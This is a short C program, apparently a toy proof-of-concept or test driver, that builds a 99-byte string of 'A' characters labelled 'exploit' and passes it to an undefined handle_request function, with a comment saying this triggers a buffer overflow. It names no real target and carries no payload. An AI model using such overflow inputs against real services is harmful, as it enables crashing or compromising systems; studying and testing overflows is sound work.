#include <stdio.h>
#include <string.h>
#include <stdlib.h>

int main() {
    char *exploit = malloc(100);
    memset(exploit, 'A', 99);
    exploit[99] = '\0'; // Null-terminate the exploit string

    // This will trigger the buffer overflow in the vulnerable code
    handle_request(exploit);
    
    free(exploit);
    return 0;
}
